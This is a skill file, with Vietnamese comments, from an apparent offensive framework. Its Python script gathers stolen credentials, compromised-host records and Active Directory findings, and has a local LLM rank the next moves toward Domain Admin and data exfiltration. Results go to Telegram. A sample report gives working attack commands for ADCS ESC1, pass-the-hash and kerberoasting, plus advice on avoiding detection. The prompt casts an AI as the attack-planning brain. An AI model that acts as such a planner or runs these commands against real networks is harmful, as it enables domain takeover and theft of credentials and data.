---
name: ai-attack-path
description: "Invoke this skill to have the AI brain (Qwen) analyze all current findings and automatically reason about the optimal attack path to Domain Admin / data exfiltration. Brain reads fleet state, creds, network map, and suggests the next 3 moves ranked by probability of success. Sends decision to Telegram."
---

# ai-attack-path: AI tự phân tích findings → đề xuất bước tiếp theo

## Concept

```
Thay vì operator phải đọc tất cả findings và tự nghĩ:
  "Có hash NTLM rồi → PtH được không? DC có SMB signing không?
   Hay nên kerberoast trước? Hay ADCS ESC1 nhanh hơn?"

→ Brain đọc tất cả context và tự trả lời + rank theo khả năng thành công
```

---

## Script chính

```python
#!/usr/bin/env python3
"""ai-attack-path.py — Qwen brain phân tích toàn bộ state → suggest next moves"""
import json, os, requests, subprocess, glob, datetime

# ── Config ────────────────────────────────────────────────────────
OLLAMA_URL = "http://172.25.0.1:11434/api/generate"
BRAIN_MODEL = "qwen2.5:32b"  # hoặc model Bi đang chạy

CFG_FILE   = "/workspace/monitor/config.json"
FLEET_FILE = "/workspace/fleet/nodes.json"
CFG        = json.load(open(CFG_FILE))   if os.path.exists(CFG_FILE)   else {}
fleet      = json.load(open(FLEET_FILE)) if os.path.exists(FLEET_FILE) else []

TG_TOKEN = CFG.get("telegram_token", "")
TG_CHAT  = CFG.get("telegram_chat_id", "")

def tg(msg):
    if TG_TOKEN and TG_CHAT:
        requests.post(f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage",
            json={"chat_id": TG_CHAT, "text": msg, "parse_mode": "Markdown"}, timeout=10)
    print(msg)

# ── Thu thập toàn bộ context ──────────────────────────────────────
def collect_context():
    ctx = {}
    
    # Fleet state
    active = [n for n in fleet if n["status"] == "active"]
    ctx["fleet"] = {
        "total_nodes": len(active),
        "nodes": [{
            "hostname": n["hostname"],
            "ip": n.get("remote","?").split(":")[0],
            "user": n.get("user","?"),
            "privilege": n.get("privesc","unknown"),
            "role": n.get("role","unknown"),
            "tags": n.get("tags",[]),
            "os": n.get("os","?"),
        } for n in active]
    }
    
    # Credentials
    cred_summary = {}
    cred_files = {
        "ntlm_hashes":    "/workspace/creds/domain-hashes.ntds",
        "pth_success":    "/workspace/creds/pth-success.txt",
        "m365_creds":     "/workspace/creds/m365-creds.txt",
        "ssh_creds":      "/workspace/creds/ssh-valid.txt",
        "kerberos_hashes":"/workspace/creds/kerberos.hashes",
        "cloud_tokens":   "/workspace/creds/cloud-tokens.txt",
        "browser_creds":  "/workspace/creds/browser-creds.txt",
    }
    for key, path in cred_files.items():
        if os.path.exists(path):
            lines = open(path).readlines()
            cred_summary[key] = {
                "count": len(lines),
                "sample": lines[0].strip()[:60] + "..." if lines else ""
            }
    ctx["credentials"] = cred_summary
    
    # Network findings
    net_ctx = {}
    if os.path.exists("/workspace/net/no-signing.txt"):
        hosts = open("/workspace/net/no-signing.txt").readlines()
        net_ctx["smb_no_signing"] = [h.strip() for h in hosts[:10]]
    
    if os.path.exists("/workspace/net/open-ports.txt"):
        net_ctx["open_services"] = open("/workspace/net/open-ports.txt").read()[:500]
    
    ctx["network"] = net_ctx
    
    # Harvest findings
    harvest_summary = []
    for harvest_file in glob.glob("/workspace/harvest/**/*.txt", recursive=True)[:5]:
        content = open(harvest_file).read()
        # Tìm keywords quan trọng
        keywords = ["password", "token", "secret", "key", "admin", "domain", "aws", "azure"]
        hits = [line.strip()[:80] for line in content.splitlines()
                if any(k in line.lower() for k in keywords)][:5]
        if hits:
            harvest_summary.append({"file": os.path.basename(harvest_file), "findings": hits})
    ctx["harvest"] = harvest_summary
    
    # AD findings
    ad_ctx = {}
    for f in ["/workspace/harvest/bloodhound/", "/workspace/creds/spns.txt",
              "/workspace/creds/asrep.txt", "/workspace/harvest/adcs-vulns.txt"]:
        if os.path.exists(f):
            ad_ctx[os.path.basename(f.rstrip("/"))] = "present"
    ctx["active_directory"] = ad_ctx
    
    # Current objective
    da_nodes = [n for n in active if n.get("privesc") in ["da"] or "da" in n.get("tags",[])]
    system_nodes = [n for n in active if n.get("privesc") == "system"]
    dc_nodes = [n for n in active if n.get("role") == "dc"]
    
    ctx["current_state"] = {
        "has_da": len(da_nodes) > 0,
        "da_count": len(da_nodes),
        "system_count": len(system_nodes),
        "dc_access": len(dc_nodes) > 0,
        "total_owned": len(active),
    }
    
    return ctx

# ── Gọi Qwen brain ────────────────────────────────────────────────
def ask_brain(context):
    ctx_json = json.dumps(context, indent=2, ensure_ascii=False)
    
    prompt = f"""You are an expert penetration tester AI. Analyze the current engagement state and recommend the top 3 next attack moves.

CURRENT ENGAGEMENT STATE:
{ctx_json}

AVAILABLE SKILLS/TECHNIQUES:
- pass-the-hash: use NTLM hashes to authenticate without cracking
- kerberoasting: extract service tickets → offline crack
- adcs-esc1: certificate-based privilege escalation  
- bloodhound-path: find shortest DA path via ACL abuse
- lateral-movement: spread to new hosts via SMB/WinRM/SSH
- cloud-attack: pivot to AWS/Azure from stolen tokens
- golden-ticket: forge Kerberos tickets with krbtgt hash
- secretsdump: dump all domain hashes from DC
- exfiltration: exfil sensitive data before ending

Respond in this EXACT JSON format:
{{
  "situation_summary": "one sentence summary of current state",
  "objective_status": "not_started|in_progress|da_achieved|data_exfilled",
  "moves": [
    {{
      "rank": 1,
      "technique": "technique_name",
      "skill_to_invoke": "artex_skill_name",
      "target": "specific host/account to target",
      "why": "why this is the best next move",
      "success_probability": "high|medium|low",
      "prerequisite": "what is needed / already have",
      "command_hint": "specific command or parameter to use"
    }},
    ... (3 moves total)
  ],
  "critical_warning": "any OPSEC risks or warnings (null if none)"
}}"""

    try:
        resp = requests.post(OLLAMA_URL, json={
            "model": BRAIN_MODEL,
            "prompt": prompt,
            "stream": False,
            "options": {"temperature": 0.1, "num_predict": 1500}
        }, timeout=120)
        
        raw = resp.json().get("response", "")
        
        # Extract JSON từ response
        import re
        json_match = re.search(r'\{.*\}', raw, re.DOTALL)
        if json_match:
            return json.loads(json_match.group())
        return {"error": "brain response not parseable", "raw": raw[:500]}
    
    except Exception as e:
        return {"error": str(e)}

# ── Format và gửi Telegram ────────────────────────────────────────
def format_report(analysis):
    if "error" in analysis:
        return f"❌ Brain error: {analysis['error']}"
    
    status_icon = {
        "not_started": "🔴",
        "in_progress":  "🟡",
        "da_achieved":  "🟢",
        "data_exfilled":"✅"
    }.get(analysis.get("objective_status",""), "⚪")
    
    lines = [
        f"🧠 *AI Attack Path Analysis*",
        f"_{datetime.datetime.now().strftime('%H:%M:%S')}_",
        "",
        f"📊 *Situation:* {analysis.get('situation_summary','?')}",
        f"{status_icon} *Status:* {analysis.get('objective_status','?')}",
        "",
        "━━━━━━━━━━━━━━━━━━━━━━━━━",
        "*Recommended Next Moves:*",
        "",
    ]
    
    prob_icon = {"high": "🟢", "medium": "🟡", "low": "🔴"}
    
    for move in analysis.get("moves", []):
        lines += [
            f"*#{move['rank']} {move['technique'].upper()}*",
            f"  {prob_icon.get(move['success_probability'],'⚪')} Probability: `{move['success_probability']}`",
            f"  🎯 Target: `{move['target']}`",
            f"  💡 Why: {move['why']}",
            f"  🔧 Skill: `{move['skill_to_invoke']}`",
            f"  ⌨️ Hint: `{move.get('command_hint','')}`",
            "",
        ]
    
    warning = analysis.get("critical_warning")
    if warning:
        lines += ["", f"⚠️ *Warning:* {warning}"]
    
    return "\n".join(lines)

# ── Main ──────────────────────────────────────────────────────────
print("[*] Collecting engagement context...")
ctx = collect_context()

print(f"[*] Context: {len(ctx['fleet']['nodes'])} nodes, "
      f"{len(ctx['credentials'])} cred types, "
      f"DA={'yes' if ctx['current_state']['has_da'] else 'no'}")

print("[*] Asking brain for attack path...")
analysis = ask_brain(ctx)

report = format_report(analysis)
tg(report)

# Save full analysis
os.makedirs("/workspace/fleet", exist_ok=True)
json.dump({
    "timestamp": datetime.datetime.now().isoformat(),
    "context": ctx,
    "analysis": analysis
}, open("/workspace/fleet/attack-path-latest.json", "w"), indent=2)

print("[+] Analysis saved: /workspace/fleet/attack-path-latest.json")
```

---

## Telegram output mẫu

```
🧠 AI Attack Path Analysis
_14:33:21_

📊 Situation: Have local admin on 6 workstations, NTLM hashes extracted, DC identified but not yet owned
🟡 Status: in_progress

━━━━━━━━━━━━━━━━━━━━━━━━━
Recommended Next Moves:

#1 ADCS-ESC1
  🟢 Probability: high
  🎯 Target: DC01.corp.local (certificate authority detected)
  💡 Why: certipy find already showed vulnerable template, faster than kerberoast
  🔧 Skill: ad-advanced (Section ADCS ESC1)
  ⌨️ Hint: certipy req -ca CORP-CA -template UserAuth -upn administrator@corp.local

#2 PASS-THE-HASH
  🟢 Probability: high  
  🎯 Target: 10.0.0.5 (FILESERVER) — SMB signing disabled
  💡 Why: have administrator hash, signing off = no relay needed
  🔧 Skill: pass-the-x (Section PtH)
  ⌨️ Hint: wmiexec DOMAIN/administrator@10.0.0.5 -hashes :HASH

#3 KERBEROASTING
  🟡 Probability: medium
  🎯 Target: svc_sql (SPN detected in /workspace/creds/spns.txt)
  💡 Why: service account likely has weak password, may have DA group membership
  🔧 Skill: pass-the-x (Section Kerberoasting)
  ⌨️ Hint: GetUserSPNs -request -dc-ip 10.0.0.1 CORP/user:pass

⚠️ Warning: 3 failed logon attempts on FILESERVER in last hour — spray carefully
```
